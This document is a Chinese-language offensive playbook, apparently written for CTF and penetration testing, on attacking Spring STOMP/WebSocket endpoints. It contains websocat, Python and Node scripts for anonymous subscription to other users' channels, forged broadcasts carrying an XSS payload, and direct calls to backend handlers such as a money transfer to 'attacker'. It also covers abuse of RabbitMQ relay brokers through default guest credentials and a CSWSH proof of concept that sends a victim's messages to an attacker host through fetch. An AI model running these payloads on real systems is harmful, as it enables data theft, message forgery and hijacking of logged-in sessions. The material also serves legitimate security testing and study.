---
title: Spring STOMP/WebSocket 未授权订阅与消息注入
categories: ["web"]
topics: ["Spring STOMP", "SockJS", "simple broker", "SUBSCRIBE 越权", "relay broker"]
signals: ["/ws/info", "Sec-WebSocket-Protocol", "stomp", "sockjs", "enableSimpleBroker"]
load_when: 目标暴露 WebSocket/SockJS 端点（/ws、/ws/info、/gs-guide-websocket）时，用于判断 simple broker 是否裸奔、越权订阅 destination、伪造 SEND 消息与借用 relay broker 打内网消息总线。
---

# Spring STOMP/WebSocket 未授权订阅与消息注入

> **适用版本**：Spring Framework 4.x–6.x 的 spring-websocket / spring-messaging；Spring Boot 1.5–3.x（`spring-boot-starter-websocket`）。simple broker 与 relay broker 的默认行为跨版本稳定，`/actuator` 侧暴露差异需核实。
> **最后更新**：2026-12-06
> **覆盖**：SockJS 指纹与 `/ws/info`、STOMP CONNECT 握手、simple broker 的订阅/发送授权空位、SUBSCRIBE 任意 destination、SEND 伪造与 `@MessageMapping` 直调、relay broker 打内网、CSWSH 与 Origin 校验、destination 枚举方法。
> **参考**：Spring Framework WebSocket 参考文档、spring-messaging `SimpleBrokerMessageHandler` / `UserDestinationMessageHandler` 源码、SockJS 协议、Spring Security WebSocket 章节。

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：`GET /ws/info` 返回 `{"entropy":-123456,"origins":["*:*"],"cookie_needed":true,"websocket":true}` —— 这是 SockJS 的握手信息，`websocket:true` 说明同时支持原生 WS 与降级传输，`origins:["*:*"]` 说明没做 Origin 限制。若路径不带 `/info`，直接对 `/ws` 发 Upgrade 请求看到 `101 Switching Protocols` 同样成立。

WebSocket 端点在 URL 上往往很"素"：`/ws`、`/websocket`、`/gs-guide-websocket`（官方 tutorial 的经典名）、`/endpoint`、`/stomp`、`/chat`、`/sockjs`。扫的时候把常见名和前端 JS 里出现过的字符串一起上。

5 分钟命令清单：

```bash
u=http://target:8080

# 1) SockJS 指纹（最省事的判定）
for p in /ws /websocket /gs-guide-websocket /stomp /sockjs /chat /endpoint; do
  echo "== $p/info"; curl -s -m 4 "$u$p/info" | head -c 300; echo
done

# 2) 原生 WS 握手（101 = 端点存在且允许升级）
curl -s -i -m 5 -N \
  -H 'Connection: Upgrade' -H 'Upgrade: websocket' \
  -H 'Sec-WebSocket-Version: 13' \
  -H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' \
  -H 'Sec-WebSocket-Protocol: v12.stomp, v11.stomp, v10.stomp' \
  "$u/ws" | head -20

# 3) 前端里找 destination 与端点名
curl -s -m 8 "$u/" | grep -oE '(/[a-z0-9._-]+\.js)' | sort -u | head -20
# 再对 main.js / bundle.js grep：subscribe(  destination  SockJS(  http://  ws://

# 4) 顺带看消息映射是否被 actuator 泄露
curl -s -m 4 "$u/actuator/mappings" | head -c 800
```

| 现象 | 推断 |
| --- | --- |
| `/ws/info` 返回 `entropy/origins/websocket` | SockJS 端点，Spring 生态，直接按本文走 |
| `/ws` Upgrade 返回 101 且回带 `Sec-WebSocket-Protocol: v12.stomp` | 服务端接受 STOMP 子协议，可用 STOMP 帧 |
| 101 但回带的是空子协议 | 非 STOMP 原生 handler，可能只是普通 WS 或 SockJS 原生传输，先看能否收 `CONNECTED` |
| `/ws/info` 404，`/ws` 200 HTML | 是普通页面路由，不是 WS 端点 |
| `/ws/info` 403 | 有 Spring Security 拦了 HTTP，但 WS 升级路径可能仍是 permitAll，继续试 `/ws` |
| 握手 401/403，但带 Cookie 时 101 | 认证绑在握手上，重点看 CSWSH（Origin 是否被校验） |
| 前端 bundle 里出现 `enableSimpleBroker` 无关，但见 `SockJS('/ws')` + `stompClient.subscribe(` | 明确的 STOMP 客户端，抓 destination 字符串 |

## 核心知识点

### 端点与传输：原生 WS、SockJS 与握手细节

Spring 的 `WebSocketHandlerRegistry.addEndpoint("/ws").withSockJS()` 会同时暴露两类路径（已验证：Spring 文档与实测一致）：

- `/ws`：原生 WebSocket 握手点（不带 SockJS 帧封装），浏览器/CLI 都可用。
- `/ws/info`：SockJS 协商信息（GET，JSON）。
- `/ws/{server-id}/{session-id}/websocket|xhr_streaming|xhr|jsonp|eventsource`：SockJS 各降级传输。

握手要点：STOMP 客户端必须在 `Sec-WebSocket-Protocol` 里带上 `v12.stomp, v11.stomp, v10.stomp` 之类的子协议，Spring 的 `SubProtocolWebSocketHandler` 靠它决定用 STOMP 解码器；不带子协议时连接可能建立但永远收不到 `CONNECTED`，或被 400 拒掉。这是新手第一个坑。

SockJS 的 `xhr_streaming` 传输在 WS 被代理/WAF 拦掉时非常有用：它就是普通 HTTP POST 长连接，服务端以 `a["..."]` 帧推送 STOMP 消息。代价是手工拼 SockJS 帧很麻烦，优先用 Node 的 `sockjs-client`。

### STOMP 帧模型与 simple broker 的授权空位

STOMP 是文本帧协议，帧 = `命令\n头:值\n\n体` + `\x00` 结束符。客户端能发的命令只有 `CONNECT`、`SUBSCRIBE`、`UNSUBSCRIBE`、`SEND`、`ACK`、`NACK`、`DISCONNECT`。

Spring 侧的关键分工：

- `@MessageMapping` 处理器挂在 `clientInboundChannel` 上，处理发往 `applicationDestinationPrefixes`（默认 `/app`）的 `SEND`。
- `SimpleBrokerMessageHandler`（`enableSimpleBroker("/topic","/queue")`）自己维护订阅表，**不做任何 destination 级授权**（已验证：官方文档明确 simple broker 不提供安全机制，安全要在 `configureClientInboundChannel` 里加 `ChannelInterceptor` 自己判 `StompCommand.SUBSCRIBE/SEND`）。
- `UserDestinationMessageHandler` 处理 `/user/**` 前缀，按 session 的 `Principal` 路由。

于是只要应用没写那个 interceptor（绝大多数 tutorial、demo、外包项目都没写），匿名 `CONNECT` 成功之后即可对任意 `/topic/**`、`/queue/**` 订阅与发送。这不是"绕过"，是框架默认语义 —— 也是本类漏洞满天飞的原因。

### SUBSCRIBE 越权：读别人的广播

订阅本身没有"鉴权失败"的错误帧，服务端会直接回 `SUBSCRIBE` 的隐式成功（simple broker 不发回执）。数据只在你订阅之后被发布时才出现，因此测试要做两件事：一是列出所有可能承载敏感数据的 destination，二是触发业务让它往那里发。

常见 destination 命名（从 tutorial 到真实项目都覆盖）：

```
/topic/public  /topic/greetings  /topic/chat  /topic/messages
/topic/notifications  /topic/user  /topic/admin  /topic/flag
/queue/errors  /queue/reply  /queue/private  /exchange/amq.topic
/user/queue/reply  /user/queue/notifications
```

CTF 里典型形态：flag 由服务端定时向 `/topic/flag` 广播，或用户的私密消息本应走 `/user/queue/msg` 却错发到 `/topic/msg` 而所有人可订。判断"是不是越权"的标准：能否在**未认证会话**里收到带他人身份字段（username、userId、token）的消息。

### SEND 伪造：广播通道与 @MessageMapping 直调

`SEND` 有两个落点，价值完全不同：

1. `destination:/topic/xxx` → 直接进 broker 的分发队列，**不经过任何业务代码**，所有订阅者都收到。这就是消息伪造/注入：前端若把消息体当 HTML 渲染就是存储型 XSS 的放大器；若是聊天室，可冒充他人发言；若是设备控制通道，可直接下发指令。
2. `destination:/app/xxx` → 命中 `@MessageMapping("/xxx")` 的方法，等价于直接调用后端业务方法，参数是 JSON 反序列化后的对象。

第 2 条是重点。`@MessageMapping` 方法里如果写的是"查库、转账、改状态"且没有 `Principal` 校验（很多代码直接 `SecurityContextHolder` 取不到人就返回 null 分支继续执行），匿名 SEND 就等于匿名 API 调用。参数绑定失败会回 `ERROR` 帧并带异常信息，正好用来判断方法签名与字段名（信息泄露 + 枚举）。

### relay broker：把 STOMP 代理成内网消息总线

`enableStompBrokerRelay("/topic","/queue")` 时，Spring 不再是 broker，只是把客户端帧转发给 RabbitMQ/ActiveMQ。默认配置里 `systemLogin/systemPasscode/clientLogin/clientPasscode` 都是 `guest/guest`（RabbitMQ 默认账号）。

后果：匿名客户端发 `SEND`/`SUBSCRIBE`，Spring 用**系统级凭据**代为操作 broker。如果该凭据权限宽松（`guest` 在默认 vhost 下常是 administrator），可以：

- `SUBSCRIBE destination:/queue/<内部队列名>` 直接读内网服务间的消息；
- `SEND destination:/exchange/<交换机>/<routing-key>` 往任意路由投毒；
- 借 RabbitMQ STOMP 的 `/topic/amq.topic`、`/exchange/...` 前缀跨越业务边界。

这条链的存在与否看 relay 是否启用：看响应头、看是否出现 `/ws/info` 之外的 broker 特征（部分部署会在 `X-Application-Context` 之类头里暴露），更可靠的是试 `SUBSCRIBE` 一个不存在的 `/queue/` 看是否回 `ERROR`（rabbit 会回，simple broker 静默）。

### @MessageMapping 鉴权缺失与用户 destination 冒用

`@MessageMapping` 的 `Principal` 来自 WS 握手的认证结果。两种典型缺口：

- 握手路径被 `permitAll`（`http.authorizeHttpRequests(a -> a.requestMatchers("/ws/**").permitAll())`），而 handler 里假设"能连上来就是登录用户" → 匿名可调全部业务方法。
- handler 用 `SimpMessageHeaderAccessor.getUser()` 取用户，但客户端可以在 `SEND` 帧里自定义 `login` 头（STOMP 1.2 之前 `login/passcode` 是帧头而不是握手的），若服务端有"从帧头取用户"的自定义 interceptor 就更容易中招。

`/user/**` 用户 destination 的语义是"按当前 session 的 Principal 路由"，正常客户端只能写 `/user/queue/x`。历史上有版本允许客户端显式指定用户名（`/user/{username}/queue/x`）从而把消息投给他人会话，具体版本区间需核实；测试方法见 Step 4，属"需实测"项，不要当成通杀。

## 攻击链与解题流程

### Step 1 定位端点、拿到子协议

**目的**：确认是 SockJS/STOMP 而不是普通 WebSocket，并拿到可用的 `Sec-WebSocket-Protocol` 组合。

**命令**：
```bash
u=http://target:8080
curl -s -i -m 4 "$u/ws/info"
curl -s -i -m 5 -N \
  -H 'Connection: Upgrade' -H 'Upgrade: websocket' \
  -H 'Sec-WebSocket-Version: 13' \
  -H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' \
  -H 'Sec-WebSocket-Protocol: v12.stomp, v11.stomp, v10.stomp' \
  "$u/ws" | head -30
```

**前提**：目标端口可达，端点名可从 JS bundle 或字典得到。

**失败分支**：`/info` 404 且握手 404 → 端点名不对，回到 JS bundle grep `new SockJS(` / `new WebSocket(`；握手 200 而非 101 → 该路径被当成 HTTP 处理，检查是否有 `/ws/` 尾斜杠差异；握手 400 且提示 subprotocol → 只保留 `v12.stomp` 单值再试。

### Step 2 建立匿名 STOMP 会话

**目的**：在不提供任何凭据的情况下拿到 `CONNECTED`，这是后续一切的前提。

**命令**（websocat，注意帧尾 `\x00` 用 `Ctrl-V Ctrl-@` 或 printf 拼）：
```bash
printf 'CONNECT\naccept-version:1.2\nheart-beat:0,0\nhost:localhost\n\n\x00' \
  | websocat -n -H 'Sec-WebSocket-Protocol: v12.stomp, v11.stomp, v10.stomp' \
      ws://target:8080/ws
```
期望回帧：
```
CONNECTED
version:1.2
heart-beat:0,0
session:abc123
user-name:anonymous
```

**前提**：Step 1 握手 101。

**失败分支**：回 `ERROR` + `message:Failed to send message to ExecutorSubscribableChannel` → 通常是没带子协议或帧格式错（头行用了空格而非冒号）；连接直接关闭无回帧 → 服务端要求认证，看是否需要 Cookie（用 `-H 'Cookie: JSESSIONID=...'`）或 `login/passcode` 头；`user-name` 出现在回帧里说明服务端认了某个身份，记下来。

### Step 3 枚举 destination 与消息映射

**目的**：找出既能读又能写的通道，优先找带 flag/敏感数据的。

**命令**：
```bash
# a) 前端 bundle
for j in $(curl -s "$u/" | grep -oE '/[a-z0-9._/-]+\.js' | sort -u); do
  echo "== $j"; curl -s "$u$j" | grep -oE '"(/(topic|queue|app|user)/[^"]{1,60})"' | sort -u
done
# b) 逐个订阅探测（每个 destination 开一个新会话，看是否有回溯消息）
# c) 发 SEND 到 /app/xxx 看是否回 ERROR（异常栈会暴露方法签名）
```

**前提**：Step 2 已 `CONNECTED`。

**失败分支**：bundle 被压缩混淆且无 destination 字面量 → 用字典（上节清单 + 项目名派生）批量订阅；`/actuator/mappings` 一般只含 HTTP 映射，别指望它给 STOMP destination（需核实具体版本）。

### Step 4 越权读取与消息伪造

**目的**：拿到他人数据，或向广播通道注入可信消息。

**命令**：
```bash
# 订阅（一个会话里可多次 SUBSCRIBE，id 必须唯一）
printf 'CONNECT\naccept-version:1.2\nhost:localhost\n\n\x00SUBSCRIBE\nid:s1\ndestination:/topic/flag\n\n\x00' \
  | websocat -n -H 'Sec-WebSocket-Protocol: v12.stomp' ws://target:8080/ws
```
```bash
# 伪造广播（不需要任何业务权限）
printf 'CONNECT\naccept-version:1.2\nhost:localhost\n\n\x00SEND\ndestination:/topic/chat\ncontent-type:application/json\n\n{"user":"admin","text":"<img src=x onerror=alert(1)>"}\x00' \
  | websocat -n -H 'Sec-WebSocket-Protocol: v12.stomp' ws://target:8080/ws
```
```bash
# 直调 @MessageMapping
printf 'CONNECT\naccept-version:1.2\nhost:localhost\n\n\x00SEND\ndestination:/app/transfer\ncontent-type:application/json\n\n{"to":"attacker","amount":100}\x00' \
  | websocat -n -H 'Sec-WebSocket-Protocol: v12.stomp' ws://target:8080/ws
```

**前提**：Step 3 得到候选 destination；simple broker 或权限宽松的 relay。

**失败分支**：`ERROR` + `AccessDeniedException` → 服务端有 inbound interceptor 鉴权，转向"先认证再订阅"（带 Cookie 重连）；订阅后长时间无消息 → 正常（广播依赖业务触发），用两个并行会话自己发自己收来自证通道可用；`/app` 前缀 404 类错误 → 换前缀（`/app`、`/api`、`/ws`），它由 `setApplicationDestinationPrefixes` 配置。

### Step 5 横向：relay broker、CSWSH 与用户 destination

**目的**：从"读一个通道"升级为"读内网消息总线"或"劫持已登录用户的会话"。

**命令**：
```bash
# relay 探测：不存在的队列在 RabbitMQ 上会回 ERROR
printf 'CONNECT\naccept-version:1.2\nhost:localhost\n\n\x00SUBSCRIBE\nid:s9\ndestination:/queue/definitely_not_exist_%d\n\n\x00' \
  | websocat -n -H 'Sec-WebSocket-Protocol: v12.stomp' ws://target:8080/ws
```
```html
<!-- CSWSH PoC：放到攻击者域名下，受害者访问即用其 Cookie 建 WS -->
<script>
const ws = new WebSocket('ws://target:8080/ws', ['v12.stomp']);
ws.onopen = () => {
  ws.send('CONNECT\naccept-version:1.2\nhost:localhost\n\n\x00');
  ws.send('SUBSCRIBE\nid:s1\ndestination:/user/queue/private\n\n\x00');
};
ws.onmessage = e => fetch('//attacker/collect?d=' + encodeURIComponent(e.data));
</script>
```

**前提**：relay 需服务端真接了 RabbitMQ/ActiveMQ；CSWSH 需"握手带 Cookie 认证 + `setAllowedOrigins("*")` 或未校验 Origin"。

**失败分支**：relay 探测静默无 `ERROR` → 是 simple broker，没有内网总线可打，回到消息内容挖掘；CSWSH 在浏览器里 101 后立刻断开 → 服务端校验了 Origin（`setAllowedOrigins("http://target")`），只能从同源 XSS 发起；`/user/` 显式用户名投递无效果 → 该版本按 session 解析，属"需核实"的古老行为，不要写进结论。

## 常见变体与绕过

- **前缀变体**：`/topic`、`/queue` 可被改成 `/topic/`、`/app`、`/ws-topic`；全部来自 `enableSimpleBroker(...)` 与 `setApplicationDestinationPrefixes(...)` 的参数，JS bundle 里 `subscribe('/xxx')` 的字符串就是答案。
- **SockJS 降级绕 WAF**：WS Upgrade 被拦时改打 `/{s}/{s}/xhr_streaming`（POST 长连接）或 `xhr`，STOMP 帧包在 SockJS 的 `a["..."]` 里。
- **Origin 白名单宽松**：`setAllowedOrigins("*")` 或 `allowed-origins: *`，配合 Cookie 认证即 CSWSH；`/ws/info` 的 `origins:["*:*"]` 是强提示。
- **双重编码 / 大小写**：destination 区分大小写，但网关正则常不区分；试 `/Topic/flag`、`/topic//flag`、`%2ftopic%2fflag`。
- **鉴权只挡 SUBSCRIBE 不挡 SEND**：interceptor 里只判了订阅命令，SEND 仍可伪造广播 —— 这是很常见的半吊子实现。
- **订阅者即受害者**：管理端页面订阅 `/topic/admin`，攻击者向该 destination 发 XSS 载荷，等于打管理员浏览器（比存储型 XSS 更隐蔽，不留 HTTP 日志）。
- **握手鉴权与帧鉴权不一致**：握手要求 Cookie，但 interceptor 不看 `Principal`，导致"登录才能连、但连上就全权限"。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本/说明 | 用途 |
| --- | --- | --- |
| websocat | ≥1.11（`-n` 不自动换行，`-H` 加头） | 交互式发 STOMP 帧，首选 |
| wscat | npm `wscat` ≥5 | 轻量 WS 交互，需手动加子协议头（新版支持 `-s`） |
| python3 + websocket-client | ≥1.6 | 脚本化，支持 `subprotocols=[...]` |
| python3 + stomp.py | ≥8 | 完整 STOMP 客户端，省去手拼帧 |
| node + sockjs-client | ≥1.6 | 走 SockJS 传输（xhr_streaming 等） |
| Burp Suite | 任意近期版本 | WebSocket 历史、改帧重放 |
| curl | ≥7.75 | 握手探测、`/ws/info` |

### 模板 1：python 批量订阅与自证通道

```python
#!/usr/bin/env python3
# usage: python3 stomp_probe.py ws://target:8080/ws /topic/flag /topic/chat
import sys, json, websocket

url = sys.argv[1]
dests = sys.argv[2:] or ["/topic/public"]
SUB = ["v12.stomp", "v11.stomp", "v10.stomp"]

ws = websocket.create_connection(url, subprotocols=SUB, timeout=10)
ws.send("CONNECT\naccept-version:1.2\nheart-beat:0,0\nhost:localhost\n\n\x00")
print(ws.recv().split("\x00")[0])
for i, d in enumerate(dests):
    ws.send(f"SUBSCRIBE\nid:s{i}\ndestination:{d}\n\n\x00")
    print("[+] subscribe", d)
# 自证：自己发一条，看能否收到（证明 simple broker 无授权）
for i, d in enumerate(dests):
    ws.send(f"SEND\ndestination:{d}\ncontent-type:application/json\n\n"
            + json.dumps({"probe": "self-" + str(i)}) + "\x00")
try:
    while True:
        data = ws.recv()
        if not data:
            break
        body = data.replace("\x00", "")
        if "MESSAGE" in body:
            print("[MSG]", body.replace("\n", " | ")[:300])
except websocket.WebSocketTimeoutException:
    print("[*] idle, no broadcast in window")
```

### 模板 2：SockJS 传输客户端（WS 被封时）

```javascript
// npm i sockjs-client stompjs
const SockJS = require('sockjs-client');
const Stomp  = require('stompjs');

const sock = new SockJS('http://target:8080/ws');
const client = Stomp.over(sock);
client.connect({}, () => {
  console.log('[+] connected (anonymous)');
  client.subscribe('/topic/flag', m => console.log('[flag]', m.body));
  client.subscribe('/user/queue/private', m => console.log('[priv]', m.body));
  client.send('/topic/chat', {}, JSON.stringify({user: 'attacker', text: 'pwn'}));
}, err => console.log('[-]', err));
setTimeout(() => process.exit(0), 20000);
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 帧尾漏 `\x00` | 服务端一直不回 `CONNECTED`，连接像"卡住" | 用 `od -c` 看最后一个字节是否 `\0`；head 行必须是 `CONNECT` 且紧跟换行 |
| 没带 `Sec-WebSocket-Protocol` | 握手 101 但收不到任何 STOMP 帧 | 加 `v12.stomp, v11.stomp, v10.stomp` 重试；对比回包头是否回显子协议 |
| 认为 `101` 就代表有漏洞 | 握手成功但业务零数据 | 必须以拿到 `CONNECTED` 并向 `/topic/*` 收发成功为证据 |
| 订阅成功 = 有数据 | 长时间静默就放弃 | 双会话自证：本会话 SEND 到同 destination，另一会话收到即通道可用 |
| `content-length` 与实际字节不符 | `ERROR` 帧或消息被截断 | 中文/多字节内容下宁可省略 `content-length`，靠 `\x00` 定界 |
| 把 `/app` 当广播通道 | SEND 后无任何订阅者收到 | `/app/**` 只命中 `@MessageMapping`，要广播只能发 `/topic|/queue` |
| 在 SockJS 传输路径上手拼 STOMP | `a[...]` 包一层导致解析失败 | 换 `sockjs-client`，或先打原生 `/ws`（无需 SockJS 帧） |
| 用 HTTP 语义理解 destination | 订阅 `/topic/flag/` 与 `/topic/flag` 结果不一致 | 严格按后端字面量，注意尾斜杠与大小写 |

## 进阶方向

- **SimpUserRegistry 泄露**：部分应用把在线用户列表通过 `/app/users` 推给前端，订阅它可直接拿到全站会话与用户名，用于定向 CSWSH。
- **STOMP 头注入**：`SEND` 帧的头值里塞 `\n` 可造成头解析歧义，个别实现借此绕过 destination 白名单（需实测）。
- **与 Spring Security 的组合**：`AbstractSecurityWebSocketMessageBrokerConfigurer` 只保护 `MESSAGE`/`SUBSCRIBE` 一部分命令，`DISCONNECT`/`UNSUBSCRIBE` 常被忽略，可做订阅表污染。
- **消息体反序列化**：relay 模式下 broker 的 `content-type` 若为 `application/x-java-serialized-object`，Spring 侧 `MappingJackson2MessageConverter` 之外的 converter 可能触发反序列化，值得对着 `convertAndSend` 的用法排查（仅推测，需实测）。
- **横向到管理端**：拿到 `/topic/admin` 的写权限后，向管理员浏览器投 XSS，再借管理员的 HTTP 会话打 `/actuator/env` 等链，组合成完整 RCE。

## 参考来源

1. Spring Framework Reference：WebSocket / STOMP — https://docs.spring.io/spring-framework/reference/web/websocket/stomp.html（访问于 2026-12-06）
2. Spring Framework Reference：WebSocket 配置与 SockJS — https://docs.spring.io/spring-framework/reference/web/websocket/fallback.html（访问于 2026-12-06）
3. Spring Framework Reference：WebSocket 安全（configureClientInboundChannel） — https://docs.spring.io/spring-framework/reference/web/websocket/stomp/authentication-authorization.html（访问于 2026-12-06）
4. Spring Messaging API：SimpleBrokerMessageHandler — https://docs.spring.io/spring-framework/docs/current/javadoc-api/org/springframework/messaging/simp/broker/SimpleBrokerMessageHandler.html（访问于 2026-12-06）
5. Spring Messaging API：UserDestinationMessageHandler — https://docs.spring.io/spring-framework/docs/current/javadoc-api/org/springframework/messaging/simp/user/UserDestinationMessageHandler.html（访问于 2026-12-06）
6. STOMP 1.2 协议规范 — https://stomp.github.io/stomp-specification-1.2.html（访问于 2026-12-06）
7. SockJS 协议与传输说明 — https://github.com/sockjs/sockjs-client（访问于 2026-12-06）
8. RabbitMQ STOMP 插件文档（destination 前缀 `/queue`、`/exchange`、`/topic`） — https://www.rabbitmq.com/docs/stomp（访问于 2026-12-06）
